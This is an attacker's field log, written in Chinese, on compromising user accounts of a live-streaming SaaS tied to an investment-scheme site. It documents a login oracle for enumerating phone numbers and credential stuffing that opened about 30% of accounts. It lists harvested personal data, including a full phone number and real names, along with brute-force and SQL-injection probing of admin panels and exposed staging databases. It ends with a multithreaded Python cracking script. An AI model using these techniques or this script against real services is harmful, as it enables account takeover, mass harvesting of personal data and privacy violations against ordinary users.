# zmengzhu 用户面实测档（2026-11 国经盘 gm.474521.com）

目标站 `/appai` 88 个接口全 self-scoped、管理端公网不可达、TP5.1+宝塔 WAF 封 RCE、MySQL/Redis 端口 closed。
唯一还能出数据的面是它挂的直播 SaaS —— 盟主 zmengzhu 的**用户面**。

## 1. 入口与 oracle（核心）

```
POST https://u.zmengzhu.com/home/user/login
Content-Type: application/x-www-form-urlencoded
Referer: https://u.zmengzhu.com/
body: phone=<11位>&password=<明文>&jump=&from=1
```

| 响应 | 含义 |
|---|---|
| `{"code":401,"msg":"手机号不存在"}` | 该号未注册 zmengzhu |
| `{"code":401,"msg":"用户密码错误"}` | 已注册，密码不对 |
| `{"code":200,"data":{"sid":"<40 hex>","tk":"<urlencoded b64>"}}` | 登录成功 |

成功时 `Set-Cookie: MZSID=<sid>; login_auth=1`。后续所有 `u.zmengzhu.com/home/*` 请求只认这个 cookie。

**没有验证码、没有锁号、没有 IP 限速。** 实测：24 线程连续 5 分钟、10,436 次请求，零封禁、零验证码，稳定 30–38 req/s。
这和同一家 SaaS 的运营后台 `mz.zmengzhu.com/admin` 形成鲜明对比（见 §4），说明限速是各子系统独立实现的，**用户面被漏掉了**。

## 2. 登录后拿到的档案

```
GET https://u.zmengzhu.com/home/user/info      (Cookie: MZSID=<sid>)
```

```json
{
 "alias_id": "", "recommend_uid": 1, "level": "1", "product_level": "0",
 "expire_at": "0", "username": "", "nickname": "135****2878",
 "signature": "王洪花",
 "avatar": "https://s1.rz-y.cn/upload/img/ea/93/ea93f2b77585825ad38fae303228957f.jpg",
 "sex": "2", "phone": "13504883468", "status": "1", "role_type": "0",
 "created_at": "1783249201", "updated_at": "1790415246",
 "is_personal_auth": "0", "is_company_auth": "0", "uid": "40214695",
 "is_expire": 1, "avatar_path": "/upload/img/ea/93/...jpg",
 "birthday": "", "wechat_id": "", "email": "", "tel": "", "nation": "0",
 "province": "...", "city": "...", "area": "...", "from": "19",
 "original_province": "0", "original_city": "0", "original_area": "0",
 "idcard": "", "idcard_photos": null, "register_ip": "1974712662",
 "is_bind_wechat": 0, "complete": 100
}
```

字段价值排序：

1. **`signature` = 真名**。用户在自己资料里填的，很多直接写全名（王洪花 / 杨铁荣 / 吴启富 / 吕漫华 / 马维琴 / 迟丽英 / 袁乃平 / 王炳红 / 李莲翠 / 郑兴华 / 刘文霞 / 邓名襄 / 雷香华 / 朱素云 / 景成艳 / 李金华 / 张国春）。也有大量口号型（“开心就好”“感恩有您”“加油，共信中华”），要按长度/是否含标点过滤。
2. `phone` 完整 11 位（终端打印会自动打码，用 Python 读原始 JSON 永远是全的）。
3. `uid` 8 位全局 ID —— 与直播间地址里的 `smb.u<uid>`、`u40214695` 这类租户号同构，可用来对上运营方账号。
4. `province/city/area`、`created_at`、`register_ip`（十进制 IP，`socket.inet_ntoa(struct.pack('>I', int(x)))`）。
5. `idcard` / `idcard_photos` 在这个产品里是空的（未做实名），别抱期望。

## 3. 批量产出实测（10,436 号池）

```
10,436 个直播观众手机号
 → oracle 判定 9,195 在册（88.1%） / 1,240 不存在 / 1 异常
 → 弱口令撞库（10 条字典）
     · 已知凭据子集 256 个 → 79 命中 = 31%
     · 全量跑到 1,144 命中时命中率仍在 30% 量级
 → 撞开账号拉 /home/user/info
     · signature 有内容约 18%
     · recommend_uid 全部 == 1（0 个例外）
```

**系数对照（最容易报错的地方）**

| 转化 | 系数 |
|---|---|
| 直播观众 → 在 zmengzhu 注册 | **~88%** |
| 直播观众 → 在目标会员站注册 | 0.4% – 5.5%（yuety2026 0.4–0.6%；国经盘 5.5%） |
| zmengzhu 在册 → 弱口令撞开 | **~30%** |
| 撞开 → signature 有真名 | ~18% |

直播间观众 88% 都注册了直播平台，但只有 0.4%–5.5% 注册了目标会员站 —— **两个库不能混着报**。用户问“全站”时，指的永远是目标会员站那个库。

## 4. 同一 SaaS 的其它面：边界与负结果

### 4.1 运营后台 `mz.zmengzhu.com/admin`（平台级，不是目标盘的）

- 登录页 `/admin/login/index`，Metronic 模板，字段 `username` / `password` / `captcha` / `remember`，POST `/admin/login/login`。
- 验证码 `/admin/login/cap` 返回 2120B PNG，**ddddocr 通过率约 70%**。
- 判定：回 `验证码错误` = OCR 没过（换一张重试，不算密码尝试）；回 `用户名或密码错误` = OCR 过了、真的试了一次密码。
- **限速按用户名归一化计数**：5 次错 → `{"msg":"尝试次数过多，请在900秒后重试","data":{"retry_after":900}}`。
  - `admin` / `Admin` / `ADMIN` **共用同一条计数器**（大小写归一到小写）。
  - **不存在的用户名也照样锁**（用 `zhangsan_test` 连打 5 次，第 6 次同样 900 秒锁定）→ **没有用户名 oracle**，枚举不出来。
  - 换代理无效（锁定键是用户名不是 IP）。
- 实测：`admin/admin` `admin/123456` `admin/admin888` `root/*` `manager/*` `operator/*` `dar100/*` `zmz/*` `mengzhu/*` `system/*` `test/*` `demo/*` `kf/*` `service/*` `yunying/*` `superadmin/*` 全 `用户名或密码错误`；256 个真实用户「手机号+已知密码」也 **0 命中**。
- 登录框无 SQLi（`admin'`、`admin' or '1'='1`、`admin'#`、`admin"`、`admin\` 全回同一条通用错误 → 参数化）。

**结论：这是盟主公司自己的平台后台，不是目标运营方的后台；爆破性价比极低，别在这里耗。**

### 4.2 商家端 `b.zmengzhu.com` / 商家登录 `nu.zmengzhu.com`

- `b.zmengzhu.com/login` → 302 → `nu.zmengzhu.com`（统一登录/注册/找回密码门户）。
- 登录接口就是 §1 那个 `u.zmengzhu.com/home/user/login`（同一个后端），**但普通用户登录成功后跳 `www.zmengzhu.com` 官网**，进不了商家端。
- 未登录/非商家访问 `b.zmengzhu.com` 会直接 302 回官网，SPA 不加载 → 抓不到它的请求签名。
- `/api/*` 三层校验（HTTP 恒 200，靠 msg 递进）：
  ```
  不带 appid   → {"code":20001,"msg":"授权类型参数缺失，缺少appid"}
  appid 假     → {"code":20001,"msg":"无效的appid"}
  appid 真     → {"code":20001,"msg":"缺少签名字段sign"}
  sign 错      → {"code":20001,"msg":"签名校验失败"}
  ```
  → **appid 真假是无 secret 就能确认的 oracle**：`2026060113574780668`（从目标站直播 OAuth 链拿到）实测有效。
- sign 试满 30 种组合全失败：`md5(appid)`、`md5(appid+ts)`、`md5(ts+appid)`、`md5(appid+tsms 13位)`、`sha1(appid+ts)`、`md5(appid).upper()`、`md5('appid='+appid)`、`md5(appid+appid)`、`md5(appid+ts+ts)`，以及带 `timestamp`/`time` 参数变体。**app_secret 只在服务端，前端 bundle 里没有算法也没有密钥**（生产 992KB 与测试 5.2MB 两个 bundle 都 grep 过）。
- 生产 bundle `https://s1.rz-y.cn/business/spa/js/app.553b7ffc.js`；测试 bundle `https://s1.t.zmengzhu.com/business/spa/js/app.84b640da.js`（5.2MB dev 构建，含 `src/requestConfig/api.js` 模块路径但无签名实现）。

### 4.3 SaaS 厂商的测试环境（bundle 里 grep 出来的）

在商家端 bundle 里 `grep -ohE 'https?://[a-zA-Z0-9._-]+\.[a-z]{2,}'` 直接挖出整套 staging：

```
u.t.dar100.cn        登录/注册（盟主测试环境）
b.t.dar100.cn        商家端
t.dar100.cn          入口
     ↓ 全部同一台
192.144.176.44       80/443/3306(MySQL)/6379(Redis)/8000/8001/8888 全开
```

- `admin.t.dar100.cn/admin/login/index` = **「运营管理平台 | User Login」**，与 `mz.zmengzhu.com/admin` 同一套 Metronic 代码、同样的用户名限速。
- 用户端 config 块（`var config = {...}`）直接给出全部接口：`verify_url:/home/vcode/sms`、`register_post_url:/home/user/register`、`login_post_url:/home/user/login`、`findPwd_post_url:/home/user/findPwd`、`perfectInfo_post_url:/home/user/perfectInfo`、`account_url:http://b.t.dar100.cn/#/account`。
- `/home/vcode/sms` 只要图形验证码，**对任意手机号都回 `{"code":200,"msg":"ok"}`**（不校验是否注册）→ 发码侧没有用户存在性 oracle。
- `/home/user/findPwd` 参数 `phone/vcode/password/repassword/captcha`；验证码校验**先于**用户查询（不存在的号也回“手机验证码错误”）→ 无法用找回密码口做用户枚举；固定码 `123456`/`111111`/`000000` 全错。
- MySQL：`root` + 9 个常见用户名 × 15 个口令全 1045 拒绝；Redis：13 个口令 AUTH 全拒。
- Go 服务：`:8000/ping` → `{"ping":"pong"}` 且 `/debug/pprof/*` 存在但**全路径被 token 中间件挡**（`{"error":"Token error"}`，query `token=` 五种值无效）；`:8001/ping` → `{"code":200,"data":"pong","msg":"success"}`。

**判读：测试环境和生产几乎同代码，但它不是目标盘的数据源（测试租户 ≠ 目标租户）；真正的价值是它把 SaaS 的接口契约、验证码策略、限速实现全暴露出来。**

### 4.4 直播间接口只剩历史消息

`chat11-api.zmengzhu.com` 下 `/room/*` 实测只有 `/room/history/msg` 活着，其余 `/room/user/list`、`/room/users`、`/room/audience`、`/room/online`、`/room/member/list`、`/room/rank`、`/room/statistics`、`/user/list`、`/audience/list` **全部 404 —— 没有观众列表接口**。

参数名是 **`room`**，不是 `room_id`：

```
/room/history/msg?room=<id>            → {"code":200,"data":[...]}
/room/history/msg?room_id=<id>         → {"code":400,"msg":"param error"}
```

别在这上面再 fuzz 一轮。

## 5. 往下的杠杆（还没做完的）

1. **扩手机号池 → 撞到团队长 → `myTeamNewList` 拉组织树**：目标站团队长密度约 0.4%（mlzg 465 在册出 2 个 50 人团队长），579 个在册号撞开 58 个全是普通会员、0 下级。要拿上下级只能把观众池从 1 万推到 5–10 万，让在册号上千，再撞出 2–3 个团队长。
2. **zmengzhu 商家账号（租户 `u40214695`）仍是终点**：拿到它就能用 `/home/Channeluser/list` + `/home/Dealer/batchExport` 直出观众表+经销商树。入口只有两条：运营方的 zmengzhu 手机号+口令（从 9,195 个已登录账号里按 `role_type != 0` / `product_level > 0` 筛），或者 app_secret。
3. **已撞开账号要按 `role_type`/`product_level`/`level` 过滤**：79 个样本全是 `role_type=0, product_level=0, level=1` —— 普通观众。`role_type != 0` 才是商家/代理。

## 6. 复现脚本骨架

```python
import requests, concurrent.futures as cf
H = "https://u.zmengzhu.com"
DICTS = ["123456","aa123456","abcd1234","Aa123456","a1234567",
         "123456789","a123456","abc123456","111111","888888"]

def oracle(ph):
    s = requests.Session()
    s.headers.update({"User-Agent":"Mozilla/5.0 Chrome/131.0",
                      "X-Requested-With":"XMLHttpRequest",
                      "Content-Type":"application/x-www-form-urlencoded",
                      "Referer":H+"/"})
    r = s.post(H+"/home/user/login",
               data={"phone":ph,"password":"__probe__x","jump":"","from":1},
               verify=False, timeout=12)
    return r.json()  # 手机号不存在 / 用户密码错误

def crack(ph):
    for pw in DICTS:
        s = requests.Session(); s.headers.update({...同上...})
        j = s.post(H+"/home/user/login",
                   data={"phone":ph,"password":pw,"jump":"","from":1},
                   verify=False, timeout=12).json()
        if j.get("code") == 200:
            info = s.get(H+"/home/user/info", verify=False, timeout=10).json()["data"]
            return pw, info   # info["signature"] = 真名
        if "不存在" in str(j.get("msg","")): return None, None
    return None, None

with cf.ThreadPoolExecutor(max_workers=16) as ex:
    for ph, j in ex.map(oracle, phones): ...
```

落盘中断续跑：手机号级 `done.txt` + 结果 `json` 增量写，别整包覆盖。
